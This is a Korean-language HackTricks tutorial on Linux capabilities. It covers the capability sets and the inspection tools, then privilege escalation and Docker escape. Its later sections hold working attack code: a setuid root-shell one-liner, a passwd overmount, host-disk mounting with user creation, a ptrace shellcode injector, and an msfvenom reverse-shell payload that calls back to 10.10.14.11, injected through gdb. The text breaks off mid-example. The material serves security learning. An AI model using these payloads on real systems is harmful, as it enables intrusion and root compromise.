# <span class="translation-source-anchor" id="linux-capabilities"></span>Linux 기능

{{#include ../../banners/hacktricks-training.md}}

Linux 기능은 **root 권한을 더 작고 구분된 단위로 나누어**, 프로세스가 권한의 일부만 가질 수 있게 합니다. 불필요하게 전체 root 권한을 부여하지 않아 위험을 최소화합니다.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="the-problem"></span>문제:

- 일반 사용자는 원시 소켓을 열거나 1024 미만의 인터넷 포트에 바인딩하는 등의 작업에 제한된 권한만 가집니다. 기능을 사용하면 전체 root 권한 대신 필요한 작업에만 권한을 부여할 수 있습니다.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-sets"></span>기능 집합:

Linux는 스레드별로 이러한 기능 집합을 노출하며, 프로세스가 자격 증명을 변경하거나 파일을 실행할 때 커널이 해당 제약을 적용합니다.<sup>[[14]](#references)</sup>

1. **상속(Inherited, CapInh)**:

   - **목적**: 실행하는 파일에 일치하는 상속 가능 파일 기능이 있을 때, `execve()` 이후 허용 집합에 포함될 수 있는 기능을 나타냅니다.
   - **기능**: 스레드의 상속 집합은 `execve()`를 거쳐도 유지됩니다. 이 집합만으로 해당 기능이 유효해지지는 않습니다.
   - **제한 사항**: 이 집합에 기능을 추가하는 것은 허용 집합과 바운딩 집합의 제약을 받습니다.<sup>[[14]](#references)</sup>

2. **유효(Effective, CapEff)**:

   - **목적**: 프로세스가 어느 시점에 실제로 사용 중인 기능을 나타냅니다.
   - **기능**: 커널이 다양한 작업에 권한을 부여할 때 확인하는 기능 집합입니다. 파일의 경우 이 집합은 파일의 허용 기능을 유효한 것으로 간주할지 나타내는 플래그일 수 있습니다.
   - **중요성**: 유효 집합은 즉각적인 권한 확인에 핵심적이며, 프로세스가 사용할 수 있는 활성 기능 집합으로 작동합니다.

3. **허용(Permitted, CapPrm)**:

   - **목적**: 프로세스가 보유할 수 있는 최대 기능 집합을 정의합니다.
   - **기능**: 프로세스는 허용 집합의 기능을 유효 집합으로 올려 해당 기능을 사용할 수 있습니다. 허용 집합에서 기능을 제거할 수도 있습니다.
   - **한계**: 이 집합에서 기능을 제거하면, 해당 기능을 부여하는 파일을 실행하거나 다른 권한 상승 과정을 거치지 않는 한 일반적으로 복원할 수 없습니다.<sup>[[14]](#references)</sup>

4. **바운딩(Bounding, CapBnd)**:

   - **목적**: `execve()` 중 파일을 통해 프로세스가 얻을 수 있는 기능과 상속 집합에 추가할 수 있는 기능을 제한합니다.
   - **기능**: 이 집합은 `fork()`를 거쳐 상속되고 `execve()`를 거쳐도 유지됩니다. 호출자에게 `CAP_SETPCAP` 권한이 있으면 이 집합에서 기능을 제거할 수 있습니다.
   - **사용 사례**: 이 집합에서 불필요한 기능을 제거하면 이후 권한을 획득할 가능성이 제한됩니다.<sup>[[14]](#references)</sup>

5. **주변(CapAmb)**:
   - **목적**: 권한이 없는 프로그램을 `execve()`로 실행한 후에도 선택한 기능을 허용 및 유효 상태로 유지합니다.
   - **기능**: 실행된 파일에 특권이 없으면 주변(ambient) 기능이 새 허용 집합과 유효 집합에 추가됩니다.
   - **제한**: 기능은 허용 집합과 상속 가능 집합 모두에 포함된 경우에만 주변 기능일 수 있습니다. set-user-ID/set-group-ID 파일이나 기능이 설정된 파일을 실행하면 주변 집합이 지워집니다.<sup>[[8]](#references)[[9]](#references)[[14]](#references)</sup>

## <span class="translation-source-anchor" id="processes--binaries-capabilities"></span>프로세스 및 바이너리 기능

### <span class="translation-source-anchor" id="processes-capabilities"></span>프로세스 기능

특정 프로세스의 기능을 확인하려면 /proc 디렉터리의 **status** 파일을 사용합니다. 더 자세한 정보를 제공하므로 Linux 기능과 관련된 정보만 살펴보겠습니다.\
실행 중인 모든 프로세스의 기능 정보는 스레드별로 관리되는 반면, 파일 기능은 확장 속성 `security.capability`에 저장됩니다.<sup>[[14]](#references)[[15]](#references)</sup>

기능 정의는 /usr/include/linux/capability.h에서 확인할 수 있습니다.

현재 프로세스의 기능은 `cat /proc/self/status` 또는 `capsh --print`로, 다른 프로세스의 기능은 `/proc/<pid>/status`에서 확인할 수 있습니다.<sup>[[15]](#references)[[26]](#references)</sup>

```bash
cat /proc/1234/status | grep Cap
cat /proc/$$/status | grep Cap #This will print the capabilities of the current process
```

대부분의 시스템에서 이 명령은 기능 관련 행 다섯 개를 반환합니다.<sup>[[15]](#references)</sup>

- CapInh = 상속된 기능
- CapPrm = 허용된 기능
- CapEff = 유효 기능
- CapBnd = 한계 집합
- CapAmb = 주변 기능 집합

```bash
#These are the typical capabilities of a root owned process (all)
CapInh: 0000000000000000
CapPrm: 0000003fffffffff
CapEff: 0000003fffffffff
CapBnd: 0000003fffffffff
CapAmb: 0000000000000000
```

이 16진수 값은 이해하기 어렵습니다. `capsh` 유틸리티를 사용하면 기능 이름으로 디코딩할 수 있습니다.<sup>[[26]](#references)</sup>

```bash
capsh --decode=0000003fffffffff
0x0000003fffffffff=cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,37
```

이제 `ping`에서 사용하는 **기능**을 확인해 보겠습니다:

```bash
cat /proc/9491/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000000000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

이 방법도 작동하지만, 더 쉽고 간편한 방법이 있습니다. 실행 중인 프로세스의 기능을 확인하려면 **getpcaps** 도구 뒤에 프로세스 ID(PID)를 입력하면 됩니다. 프로세스 ID 목록도 입력할 수 있습니다.<sup>[[22]](#references)</sup>

```bash
getpcaps 1234
```

네트워크를 감시할 수 있도록 바이너리에 `cap_net_admin` 및 `cap_net_raw`를 부여한 뒤 `tcpdump`의 기능을 확인해 보겠습니다(`tcpdump`는 프로세스 9562에서 실행 중입니다).<sup>[[22]](#references)[[25]](#references)</sup>

```bash
#The following command give tcpdump the needed capabilities to sniff traffic
$ setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump

$ getpcaps 9562
Capabilities for `9562': = cap_net_admin,cap_net_raw+ep

$ cat /proc/9562/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000003000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

$ capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

보시다시피 기능은 프로세스를 검사하는 두 가지 방법에서 얻은 결과와 일치합니다. `getpcaps` 도구는 libcap을 사용해 대상 프로세스의 기능을 조회하고 텍스트 형식으로 출력하며, 하나 이상의 PID를 입력받습니다.<sup>[[22]](#references)</sup>

### <span class="translation-source-anchor" id="binaries-capabilities"></span>바이너리 기능

바이너리에는 실행 중에 적용되는 파일 기능이 있을 수 있습니다. 예를 들어 `ping` 바이너리에 `cap_net_raw` 기능이 설정되어 있을 수 있습니다.<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/ping
/usr/bin/ping = cap_net_raw+ep
```

`getcap -r`을 사용해 **기능이 설정된 바이너리를 검색**할 수 있습니다.<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="dropping-capabilities-with-capsh"></span>capsh로 기능 제거하기

기본 바운딩 세트에서 `CAP_NET_RAW`를 제거하면, 해당 기능이 필요한 프로그램은 더 이상 이를 사용할 수 없습니다.<sup>[[26]](#references)</sup>

```bash
capsh --drop=cap_net_raw --print -- -c "tcpdump"
```

_capsh_ 자체의 출력 외에도 _tcpdump_ 명령어에서도 오류가 발생해야 합니다.

> /bin/bash: /usr/sbin/tcpdump: 작업이 허용되지 않음

이 오류는 바운딩 세트에서 `CAP_NET_RAW`를 제거한 후에는 `tcpdump`가 요청된 파일 기능으로 실행될 수 없음을 보여 줍니다.

### <span class="translation-source-anchor" id="remove-capabilities"></span>기능 제거

`setcap -r`를 사용하여 파일의 기능을 제거할 수 있습니다.<sup>[[25]](#references)</sup>

```bash
setcap -r </path/to/binary>
```

## <span class="translation-source-anchor" id="user-capabilities"></span>사용자 기능

Linux는 로그인 사용자에게 파일 기능을 직접 할당하지 않지만, `pam_cap` PAM 모듈은 인증된 세션에 상속 가능한 기능을 설정할 수 있으며, 이때 `/etc/security/capability.conf`를 사용합니다.<sup>[[16]](#references)</sup> 각 항목은 쉼표로 구분된 기능 이름 또는 번호를 한 명 이상의 사용자 이름에 매핑합니다. <sup>[[17]](#references)</sup>
파일 예시:

```bash
# Simple
cap_sys_ptrace               developer
cap_net_raw                  user1

# Multiple capablities
cap_net_admin,cap_net_raw    jrnetadmin
# Identical, but with numeric values
12,13                        jrnetadmin

# Combining names and numerics
cap_sys_admin,22,25          jrsysadmin
```

## <span class="translation-source-anchor" id="environment-capabilities"></span>환경 기능

다음 프로그램을 컴파일하면 **기능을 제공하는 환경에서 bash 셸을 실행**할 수 있습니다.<sup>[[14]](#references)</sup>

```c:ambient.c
/*
 * Test program for the ambient capabilities
 *
 * compile using:
 * gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
 * Set effective, inherited and permitted capabilities to the compiled binary
 * sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
 *
 * To get a shell with additional caps that can be inherited do:
 *
 * ./ambient /bin/bash
 */

#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <errno.h>
#include <sys/prctl.h>
#include <linux/capability.h>
#include <cap-ng.h>

static void set_ambient_cap(int cap) {
  int rc;
  capng_get_caps_process();
  rc = capng_update(CAPNG_ADD, CAPNG_INHERITABLE, cap);
  if (rc) {
    printf("Cannot add inheritable cap\n");
    exit(2);
  }
  capng_apply(CAPNG_SELECT_CAPS);
  /* Note the two 0s at the end. Kernel checks for these */
  if (prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_RAISE, cap, 0, 0)) {
    perror("Cannot set cap");
    exit(1);
  }
}
void usage(const char * me) {
  printf("Usage: %s [-c caps] new-program new-args\n", me);
  exit(1);
}
int default_caplist[] = {
  CAP_NET_RAW,
  CAP_NET_ADMIN,
  CAP_SYS_NICE,
  -1
};
int * get_caplist(const char * arg) {
  int i = 1;
  int * list = NULL;
  char * dup = strdup(arg), * tok;
  for (tok = strtok(dup, ","); tok; tok = strtok(NULL, ",")) {
    list = realloc(list, (i + 1) * sizeof(int));
    if (!list) {
      perror("out of memory");
      exit(1);
    }
    list[i - 1] = atoi(tok);
    list[i] = -1;
    i++;
  }
  return list;
}
int main(int argc, char ** argv) {
  int rc, i, gotcaps = 0;
  int * caplist = NULL;
  int index = 1; // argv index for cmd to start
  if (argc < 2)
    usage(argv[0]);
  if (strcmp(argv[1], "-c") == 0) {
    if (argc <= 3) {
      usage(argv[0]);
    }
    caplist = get_caplist(argv[2]);
    index = 3;
  }
  if (!caplist) {
    caplist = (int * ) default_caplist;
  }
  for (i = 0; caplist[i] != -1; i++) {
    printf("adding %d to ambient list\n", caplist[i]);
    set_ambient_cap(caplist[i]);
  }
  printf("Ambient forking shell\n");
  if (execv(argv[index], argv + index))
    perror("Cannot exec");
  return 0;
}
```

```bash
gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
./ambient /bin/bash
```

**컴파일된 ambient 바이너리가 실행한 bash** 안에서 **새 기능**을 확인할 수 있습니다(일반 사용자는 "current" 섹션에 기능이 없습니다).<sup>[[14]](#references)</sup>

```bash
capsh --print
Current: = cap_net_admin,cap_net_raw,cap_sys_nice+eip
```

> [!CAUTION]
> 허용 집합과 상속 가능 집합 양쪽에 모두 있는 기능만 **추가할 수 있습니다** .<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-awarecapability-dumb-binaries"></span>기능 인식/기능 무시 바이너리

기능 무시 바이너리란 파일 기능이 설정되어 있지만 이를 관리하는 데 libcap을 사용하지 않는 프로그램입니다. 파일의 effective 비트가 설정되어 있으면 커널은 파일의 허용 기능을 프로세스의 effective 집합에 활성화합니다. 프로세스가 허용된 기능을 모두 얻지 못하면 실행이 실패할 수 있습니다.<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="service-capabilities"></span>서비스 기능

루트로 실행되는 시스템 서비스는 실행 환경에서 제한하지 않는 한 광범위한 기능을 유지할 수 있습니다. systemd 유닛에서 `User=`는 서비스 사용자를 지정하고, `AmbientCapabilities=`는 실행 프로세스의 ambient 집합에 지정된 기능을 추가합니다.<sup>[[18]](#references)</sup>

```bash
[Service]
User=bob
AmbientCapabilities=CAP_NET_BIND_SERVICE
```

## <span class="translation-source-anchor" id="capabilities-in-docker-containers"></span>Docker 컨테이너의 기능

Docker는 기본 기능 집합으로 컨테이너를 시작하며, 이를 `--cap-add` 및 `--cap-drop`으로 변경할 수 있습니다. 예제 컨테이너는 `amicontained`로 검사할 수 있습니다.<sup>[[19]](#references)[[24]](#references)</sup>

```bash
docker run --rm -it  r.j3ss.co/amicontained bash
Capabilities:
	BOUNDING -> chown dac_override fowner fsetid kill setgid setuid setpcap net_bind_service net_raw sys_chroot mknod audit_write setfcap

# Add a capabilities
docker run --rm -it --cap-add=SYS_ADMIN r.j3ss.co/amicontained bash

# Add all capabilities
docker run --rm -it --cap-add=ALL r.j3ss.co/amicontained bash

# Remove all and add only one
docker run --rm -it  --cap-drop=ALL --cap-add=SYS_PTRACE r.j3ss.co/amicontained bash
```

## <span class="translation-source-anchor" id="privesccontainer-escape"></span>권한 상승/컨테이너 탈출

기능은 (예: chroot를 설정하고 소켓에 바인딩한 후) **권한이 필요한 작업을 수행한 다음 자체 프로세스를 제한하려는 경우** 유용합니다. 하지만 악의적인 명령이나 인수를 전달해 악용될 수 있으며, 이 명령이나 인수는 루트 권한으로 실행됩니다.<sup>[[2]](#references)</sup>

`setcap`을 사용하여 프로그램에 파일 기능을 강제로 설정하고, `getcap`으로 이를 조회할 수 있습니다.<sup>[[23]](#references)[[25]](#references)</sup>

```bash
#Set Capability
setcap cap_net_raw+ep /sbin/ping

#Get Capability
getcap /sbin/ping
/sbin/ping = cap_net_raw+ep
```

파일 capability 텍스트에서 `+ep`는 지정된 capability를 유효 및 허용 집합에 추가하고, `-`는 선택한 플래그를 제거합니다.<sup>[[21]](#references)</sup>

capability가 설정된 프로그램을 시스템이나 폴더에서 찾으려면 `getcap -r`를 사용합니다.<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="exploitation-example"></span>악용 예시

다음 예시에서는 바이너리 `/usr/bin/python2.6`이 권한 상승에 취약한 것으로 확인됩니다:

```bash
setcap cap_setuid+ep /usr/bin/python2.7
/usr/bin/python2.7 = cap_setuid+ep

#Exploit
/usr/bin/python2.7 -c 'import os; os.setuid(0); os.system("/bin/bash");'
```

`tcpdump`가 **모든 사용자가 패킷을 스니핑할 수 있도록 허용하는 데** 필요한 **capability** :

```bash
setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump
getcap /usr/sbin/tcpdump
/usr/sbin/tcpdump = cap_net_admin,cap_net_raw+eip
```

### <span class="translation-source-anchor" id="the-special-case-of-an-omitted-capability-name"></span>capability 이름을 생략하는 특수한 경우

libcap 텍스트 형식에서 `getcap myelf` 명령이 `myelf =ep`를 출력하면, 실행 프로세스의 제한 집합, 사용자 네임스페이스 및 기타 실행 제약 조건에 따라 **모든 capability**가 유효 및 허용으로 표시된다는 뜻입니다. 빈 파일 capability 집합은 `myelf =`입니다(`e` 또는 `p`가 없음). 이는 capability 속성이 없는 파일과는 다릅니다. `=ep` 파일 자체가 프로세스 UID를 root로 바꾸지는 않지만, `CAP_DAC_READ_SEARCH` 또는 `CAP_DAC_OVERRIDE`를 사용할 수 있는 프로그램은 Unix UID만으로는 읽을 수 없는 파일을 읽을 수 있습니다. 입력 옵션을 권한이 필요한 파일 읽기 경로로 간주하기 전에 실제 실행 파일의 파일 모드, 네임스페이스 및 유효 capability를 확인하세요. libcap의 [capability 텍스트 형식](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html) 및 [빈 값의 동작](https://man7.org/linux/man-pages/man8/getcap.8.html)을 참조하세요.<sup>[[14]](#references)</sup>

## CAP_SYS_ADMIN

**[`CAP_SYS_ADMIN`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** 은 매우 강력한 Linux capability로, 장치 마운트나 커널 기능 조작 같은 광범위한 **관리자 권한**을 제공하므로 거의 root 수준의 권한으로 여겨지는 경우가 많습니다. 전체 시스템을 모방하는 컨테이너에는 필수적이지만, **`CAP_SYS_ADMIN`은 권한 상승 및 시스템 침해 가능성 때문에 심각한 보안 문제를 초래합니다**. 특히 컨테이너 환경에서 그렇습니다. 따라서 이 capability를 사용할 때는 엄격한 보안 평가와 신중한 관리가 필요하며, 공격 표면을 최소화하고 **최소 권한 원칙**을 준수하도록 애플리케이션 전용 컨테이너에서는 이 capability를 제거하는 것이 바람직합니다.<sup>[[14]](#references)</sup>

네임스페이스 전환에서는 범위가 중요합니다. `setns()`는 대상 네임스페이스를 소유한 사용자 네임스페이스를 기준으로 `CAP_SYS_ADMIN`을 확인합니다. 마운트 네임스페이스에 진입하려면 호출자의 사용자 네임스페이스에 `CAP_SYS_CHROOT`도 있어야 합니다. 따라서 비공개로 재매핑된 사용자 네임스페이스 안에서만 보유한 capability로는 초기 호스트 네임스페이스에 임의로 진입할 수 없습니다.<sup>[[14]](#references)</sup>

**바이너리를 사용한 예시**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_admin+ep
```

Python을 사용하면 수정된 _passwd_ 파일을 실제 _passwd_ 파일 위에 마운트할 수 있습니다:

```bash
cp /etc/passwd ./ #Create a copy of the passwd file
openssl passwd -1 -salt abc password #Get hash of "password"
vim ./passwd #Change roots passwords of the fake passwd file
```

마지막으로 수정된 `passwd` 파일을 `/etc/passwd`에 **마운트**합니다:

```python
from ctypes import *
libc = CDLL("libc.so.6")
libc.mount.argtypes = (c_char_p, c_char_p, c_char_p, c_ulong, c_char_p)
MS_BIND = 4096
source = b"/path/to/fake/passwd"
target = b"/etc/passwd"
filesystemtype = b"none"
options = b"rw"
mountflags = MS_BIND
libc.mount(source, target, filesystemtype, mountflags, options)
```

그러면 "password"를 사용해 **root로 `su`할 수 있습니다** .

**환경을 사용한 예시(Docker 탈출)**

다음 명령을 사용해 Docker 컨테이너 내부에서 활성화된 capability를 확인할 수 있습니다:

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

이전 출력에서 SYS_ADMIN capability가 활성화되어 있는 것을 확인할 수 있습니다.<sup>[[14]](#references)</sup>

- **마운트**

적절한 장치 및 네임스페이스 접근 권한이 있으면 Docker 컨테이너에서 **호스트 디스크를 마운트하고 그 내용을 액세스할 수** 있습니다. 장치 노드는 실제 호스트 장치를 나타내야 하고, 장치 cgroup에서 해당 장치를 허용해야 합니다. 블록 기반 파일 시스템을 마운트하려면 초기 사용자 네임스페이스에서 `CAP_SYS_ADMIN`이 필요합니다.<sup>[[14]](#references)</sup>

```bash
lsblk -o NAME,PATH,TYPE,SIZE,FSTYPE,MOUNTPOINTS
node_root_device=/dev/sda1 # Replace with the validated filesystem partition or LV.
mkdir -p /mnt/host
mount -o ro "${node_root_device}" /mnt/host
cat /mnt/host/etc/hostname
umount /mnt/host
```

- **전체 접근**

이전 방법으로 호스트 디스크에 접근할 수 있었습니다.\
호스트에서 **ssh** 서버를 실행하고 있다면, **마운트된 디스크 안에 사용자를 생성**하고 SSH로 접속할 수 있습니다.<sup>[[14]](#references)</sup>

```bash
#Like in the example before, the first step is to mount the docker host disk
node_root_device=/dev/sda1
mount "${node_root_device}" /mnt/host

#Then, search for open ports inside the docker host
nc -v -n -w2 -z 172.17.0.1 1-65535
(UNKNOWN) [172.17.0.1] 2222 (?) open

#Finally, create a new user inside the docker host and use it to access via SSH
chroot /mnt/host adduser john
ssh john@172.17.0.1 -p 2222
```

`/mnt/host` 아래에서 직접 읽고 쓰는 것만으로 이미 호스트 파일 시스템에 접근한 것입니다. 마지막의 `chroot`는 경로명을 편리하게 다루기 위한 것일 뿐이며, 추가로 `CAP_SYS_CHROOT`가 필요합니다. 탈출을 가능하게 하는 단계는 아닙니다.

## CAP_SYS_PTRACE

`CAP_SYS_PTRACE`를 사용하면 프로세스가 자신의 PID 네임스페이스에서 보이는 다른 프로세스를 추적하고 검사할 수 있습니다. Docker 컨테이너에서 호스트 프로세스를 대상으로 하려면 `--pid=host`로 호스트 PID 네임스페이스를 공유하거나, 대상이 포함된 네임스페이스에 참여해야 합니다.<sup>[[14]](#references)[[20]](#references)</sup>

**[`CAP_SYS_PTRACE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** 는 `ptrace(2)`가 제공하는 디버깅 및 시스템 호출 추적 기능과 `process_vm_readv(2)`, `process_vm_writev(2)` 같은 프로세스 간 메모리 접근 호출을 사용할 수 있게 합니다. 진단 및 모니터링에 유용하지만, `CAP_SYS_PTRACE`를 활성화한 상태에서 `ptrace(2)`에 대한 seccomp 필터와 같은 제한 조치를 적용하지 않으면 시스템 보안이 크게 약화될 수 있습니다. 특히 seccomp가 부과하는 제한을 비롯한 다른 보안 제한을 우회하는 데 악용될 수 있습니다. 이는 [이와 같은 개념 증명(PoC)](https://gist.github.com/thejh/8346f47e359adecd1d53)에서 확인할 수 있습니다.<sup>[[10]](#references)</sup>

**바이너리를 사용한 예(python)**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_ptrace+ep
```

```python
import ctypes
import sys
import struct
# Macros defined in <sys/ptrace.h>
# https://code.woboq.org/qt5/include/sys/ptrace.h.html
PTRACE_POKETEXT = 4
PTRACE_GETREGS = 12
PTRACE_SETREGS = 13
PTRACE_ATTACH = 16
PTRACE_DETACH = 17
# Structure defined in <sys/user.h>
# https://code.woboq.org/qt5/include/sys/user.h.html#user_regs_struct
class user_regs_struct(ctypes.Structure):
    _fields_ = [
        ("r15", ctypes.c_ulonglong),
        ("r14", ctypes.c_ulonglong),
        ("r13", ctypes.c_ulonglong),
        ("r12", ctypes.c_ulonglong),
        ("rbp", ctypes.c_ulonglong),
        ("rbx", ctypes.c_ulonglong),
        ("r11", ctypes.c_ulonglong),
        ("r10", ctypes.c_ulonglong),
        ("r9", ctypes.c_ulonglong),
        ("r8", ctypes.c_ulonglong),
        ("rax", ctypes.c_ulonglong),
        ("rcx", ctypes.c_ulonglong),
        ("rdx", ctypes.c_ulonglong),
        ("rsi", ctypes.c_ulonglong),
        ("rdi", ctypes.c_ulonglong),
        ("orig_rax", ctypes.c_ulonglong),
        ("rip", ctypes.c_ulonglong),
        ("cs", ctypes.c_ulonglong),
        ("eflags", ctypes.c_ulonglong),
        ("rsp", ctypes.c_ulonglong),
        ("ss", ctypes.c_ulonglong),
        ("fs_base", ctypes.c_ulonglong),
        ("gs_base", ctypes.c_ulonglong),
        ("ds", ctypes.c_ulonglong),
        ("es", ctypes.c_ulonglong),
        ("fs", ctypes.c_ulonglong),
        ("gs", ctypes.c_ulonglong),
    ]

libc = ctypes.CDLL("libc.so.6")

pid=int(sys.argv[1])

# Define argument type and respone type.
libc.ptrace.argtypes = [ctypes.c_uint64, ctypes.c_uint64, ctypes.c_void_p, ctypes.c_void_p]
libc.ptrace.restype = ctypes.c_uint64

# Attach to the process
libc.ptrace(PTRACE_ATTACH, pid, None, None)
registers=user_regs_struct()

# Retrieve the value stored in registers
libc.ptrace(PTRACE_GETREGS, pid, None, ctypes.byref(registers))
print("Instruction Pointer: " + hex(registers.rip))
print("Injecting Shellcode at: " + hex(registers.rip))

# Shell code copied from exploit db. https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c
shellcode = "\x48\x31\xc0\x48\x31\xd2\x48\x31\xf6\xff\xc6\x6a\x29\x58\x6a\x02\x5f\x0f\x05\x48\x97\x6a\x02\x66\xc7\x44\x24\x02\x15\xe0\x54\x5e\x52\x6a\x31\x58\x6a\x10\x5a\x0f\x05\x5e\x6a\x32\x58\x0f\x05\x6a\x2b\x58\x0f\x05\x48\x97\x6a\x03\x5e\xff\xce\xb0\x21\x0f\x05\x75\xf8\xf7\xe6\x52\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x53\x48\x8d\x3c\x24\xb0\x3b\x0f\x05"

# Inject the shellcode into the running process byte by byte.
for i in xrange(0,len(shellcode),4):
    # Convert the byte to little endian.
    shellcode_byte_int=int(shellcode[i:4+i].encode('hex'),16)
    shellcode_byte_little_endian=struct.pack("<I", shellcode_byte_int).rstrip('\x00').encode('hex')
    shellcode_byte=int(shellcode_byte_little_endian,16)

    # Inject the byte.
    libc.ptrace(PTRACE_POKETEXT, pid, ctypes.c_void_p(registers.rip+i),shellcode_byte)

print("Shellcode Injected!!")

# Modify the instuction pointer
registers.rip=registers.rip+2

# Set the registers
libc.ptrace(PTRACE_SETREGS, pid, None, ctypes.byref(registers))
print("Final Instruction Pointer: " + hex(registers.rip))

# Detach from the process.
libc.ptrace(PTRACE_DETACH, pid, None, None)
```

**바이너리를 사용한 예(gdb)**

`ptrace` 기능이 있는 `gdb`:

```
/usr/bin/gdb = cap_sys_ptrace+ep
```

디버거에 capability가 있다는 사실은 검토 단서일 뿐입니다. 현재 프로세스가 해당 파일을 실행할 수 있는지(그룹 및 ACL 권한 포함), 실행 후 `CAP_SYS_PTRACE`가 유효한지, 더 높은 권한을 가진 대상이 동일한 PID 네임스페이스에서 보이고 연결 가능한지 확인하세요. `no_new_privs`, `nosuid` 마운트, capability 경계 집합, Yama, seccomp 또는 LSM에 따라 결과가 달라질 수 있습니다. [`capabilities(7)`](https://man7.org/linux/man-pages/man7/capabilities.7.html) 및 [커널의 Yama 문서](https://docs.kernel.org/admin-guide/LSM/Yama.html)를 참조하세요. 대상에 연결하지 않고 파일 및 프로세스 메타데이터를 열거합니다.

msfvenom으로 셸코드를 생성해 gdb를 통해 메모리에 주입합니다

```python
# msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.11 LPORT=9001 -f py -o revshell.py
buf =  b""
buf += b"\x6a\x29\x58\x99\x6a\x02\x5f\x6a\x01\x5e\x0f\x05"
buf += b"\x48\x97\x48\xb9\x02\x00\x23\x29\x0a\x0a\x0e\x0b"
buf += b"\x51\x48\x89\xe6\x6a\x10\x5a\x6a\x2a\x58\x0f\x05"
buf += b"\x6a\x03\x5e\x48\xff\xce\x6a\x21\x58\x0f\x05\x75"
buf += b"\xf6\x6a\x3b\x58\x99\x48\xbb\x2f\x62\x69\x6e\x2f"
buf += b"\x73\x68\x00\x53\x48\x89\xe7\x52\x57\x48\x89\xe6"
buf += b"\x0f\x05"

# Divisible by 8
payload = b"\x90" * (-len(buf) % 8) + buf

# Change endianess and print gdb lines to load the shellcode in RIP directly
for i in range(0, len(buf), 8):
	chunk = payload[i:i+8][::-1]
	chunks = "0x"
	for byte in chunk:
		chunks += f"{byte:02x}"

	print(f"set {{long}}($rip+{i}) = {chunks}")
```

gdb로 루트 프로세스를 디버깅하고 앞서 생성한 gdb 명령을 복사해 붙여 넣습니다:

```bash
# Let's write the commands to a file
echo 'set {long}($rip+0) = 0x296a909090909090
set {long}($rip+8) = 0x5e016a5f026a9958
set {long}($rip+16) = 0x0002b9489748050f
set {long}($rip+24) = 0x48510b0e0a0a2923
set {long}($rip+32) = 0x582a6a5a106ae689
set {long}($rip+40) = 0xceff485e036a050f
set {long}($rip+48) = 0x6af675050f58216a
set {long}($rip+56) = 0x69622fbb4899583b
set {long}($rip+64) = 0x8948530068732f6e
set {long}($rip+72) = 0x050fe689485752e7
c' > commands.gdb
# In this case there was a sleep run by root
## NOTE that the process you abuse will die after the shellcode
